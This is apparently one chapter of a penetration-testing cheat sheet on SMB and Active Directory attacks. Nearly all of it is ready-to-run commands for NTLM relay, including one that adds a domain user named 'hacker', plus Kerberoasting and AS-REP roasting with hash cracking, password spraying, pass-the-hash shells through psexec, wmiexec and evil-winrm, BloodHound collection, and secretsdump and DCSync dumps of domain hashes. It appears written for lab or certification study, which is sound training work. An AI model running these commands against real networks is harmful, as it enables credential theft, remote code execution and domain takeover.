[◀ Prev: Windows Enumeration](03-windows-enumeration.md) · [🏠 Index](README.md) · [Next: Web Application Attacks on Windows ▶](05-web-attacks.md)

---

# 04 · SMB & Active Directory Attacks

## 4.1 NTLM Relay Attacks

> **Note:** NTLM relay requires SMB signing to be disabled on the target. Check with: crackmapexec smb TARGET --gen-relay-list relay_targets.txt — hosts marked with signing:False are vulnerable.

```bash
# Step 1: Check SMB signing status

crackmapexec smb 10.10.11.0/24 --gen-relay-list smb/relay_targets.txt
# File contains IPs with SMB signing disabled

# Step 2: Disable SMB and HTTP in Responder config
sudo sed -i 's/^SMB = On/SMB = Off/' /etc/responder/Responder.conf
sudo sed -i 's/^HTTP = On/HTTP = Off/' /etc/responder/Responder.conf

# Step 3: Start ntlmrelayx
impacket-ntlmrelayx -tf smb/relay_targets.txt -smb2support
impacket-ntlmrelayx -tf smb/relay_targets.txt -smb2support -i   # Interactive shell
impacket-ntlmrelayx -tf smb/relay_targets.txt -smb2support -c 'net user hacker
P@ssw0rd! /add /domain'

# Step 4: Start Responder to capture and relay auth
sudo responder -I tun0

# Incoming NTLM auth will be relayed to targets in list
# SAM hashes or interactive shells returned
```

## 4.2 Kerberoasting

```bash
# From Kali — requires valid domain credentials
impacket-GetUserSPNs domain.local/user:pass -dc-ip $TARGET -request
impacket-GetUserSPNs domain.local/user:pass -dc-ip $TARGET -request -outputfile
kerberos/spn.hash

# Crack TGS hashes (mode 13100)
hashcat -m 13100 kerberos/spn.hash /usr/share/wordlists/rockyou.txt
hashcat -m 13100 kerberos/spn.hash rockyou.txt -r /usr/share/hashcat/rules/best64.rule
john --wordlist=rockyou.txt kerberos/spn.hash --format=krb5tgs

# From Windows shell (if on domain-joined machine)
# Rubeus.exe kerberoast /outfile:C:\Temp\kerb.hash
# Import-Module PowerView.ps1; Invoke-Kerberoast -OutputFormat Hashcat
```

## 4.3 AS-REP Roasting

```bash
# Accounts with 'Do not require Kerberos pre-authentication' flag

# Without credentials — needs username list
impacket-GetNPUsers domain.local/ -dc-ip $TARGET -no-pass -usersfile users.txt

# With credentials — finds all vulnerable accounts automatically
impacket-GetNPUsers domain.local/user:pass -dc-ip $TARGET -request

# Crack (mode 18200)
hashcat -m 18200 kerberos/asrep.hash /usr/share/wordlists/rockyou.txt
john --wordlist=rockyou.txt kerberos/asrep.hash --format=krb5asrep
```

## 4.4 Password Spraying

```bash
# ALWAYS check lockout policy before spraying
crackmapexec smb $TARGET --pass-pol -u '' -p ''
enum4linux-ng -P $TARGET

# crackmapexec spray
crackmapexec smb $TARGET -u users.txt -p 'Winter2024!' --continue-on-success
crackmapexec smb $TARGET -u users.txt -p passwords.txt --continue-on-success

# kerbrute spray (less noisy — uses Kerberos not NTLM)
kerbrute passwordspray --dc $TARGET -d domain.local users.txt 'Password123!'

# WinRM spray
crackmapexec winrm $TARGET -u users.txt -p 'Password123!' --continue-on-success
```

## 4.5 Pass-the-Hash (PTH)

```bash
# crackmapexec PTH across subnet
crackmapexec smb $TARGET -u Administrator -H 'NTLM_HASH'
crackmapexec smb 10.10.10.0/24 -u Administrator -H 'NTLM_HASH' --continue-on-success

# impacket psexec / wmiexec / smbexec with PTH
impacket-psexec domain.local/Administrator@$TARGET -hashes ':NTLM_HASH'
impacket-wmiexec domain.local/Administrator@$TARGET -hashes ':NTLM_HASH'
impacket-smbexec domain.local/Administrator@$TARGET -hashes ':NTLM_HASH'

# evil-winrm with NTLM hash
evil-winrm -i $TARGET -u Administrator -H 'NTLM_HASH'

# xfreerdp with restricted admin mode (PTH via RDP)
xfreerdp /u:Administrator /pth:NTLM_HASH /v:$TARGET /cert-ignore
```

## 4.6 BloodHound Collection and Analysis

```bash
# Collect from Kali (bloodhound-python)
bloodhound-python -u user -p pass -d domain.local -ns $TARGET -c All
bloodhound-python -u user -p pass -d domain.local -ns $TARGET -c All --zip

# Or just DCOnly for faster DC-focused collection
bloodhound-python -u user -p pass -d domain.local -ns $TARGET -c DCOnly

# Collect from Windows shell (SharpHound)
# Upload SharpHound.exe to target
.\SharpHound.exe -c All --ZipFileName loot.zip
.\SharpHound.exe --CollectionMethod All,LoggedOn

# Start BloodHound
sudo neo4j start
bloodhound &
# Upload JSON or ZIP files

# Key BloodHound queries to run:

# 'Find all Domain Admins'
# 'Shortest Paths to Domain Admins'
# 'Find Kerberoastable Users with most privileges'
# 'Find AS-REP Roastable Users'
# 'Shortest Paths to High Value Targets'
# 'Find Computers where Domain Users are Local Admins'
# 'Find Principals with DCSync Rights'
```

## 4.7 Secretsdump — Remote Credential Extraction

```bash
# Dump SAM hashes from remote host
impacket-secretsdump domain.local/Administrator:pass@$TARGET
impacket-secretsdump domain.local/Administrator@$TARGET -hashes ':NTLM'

# DCSync — dump ALL domain hashes (requires DA or Replication rights)
impacket-secretsdump -just-dc domain.local/Administrator:pass@DC_IP
impacket-secretsdump -just-dc-ntlm domain.local/Administrator:pass@DC_IP

# crackmapexec secretsdump
crackmapexec smb $TARGET -u Administrator -p pass --sam
crackmapexec smb $TARGET -u Administrator -p pass --lsa
crackmapexec smb $TARGET -u Administrator -p pass --ntds
```

---

[◀ Prev: Windows Enumeration](03-windows-enumeration.md) · [🏠 Index](README.md) · [Next: Web Application Attacks on Windows ▶](05-web-attacks.md)
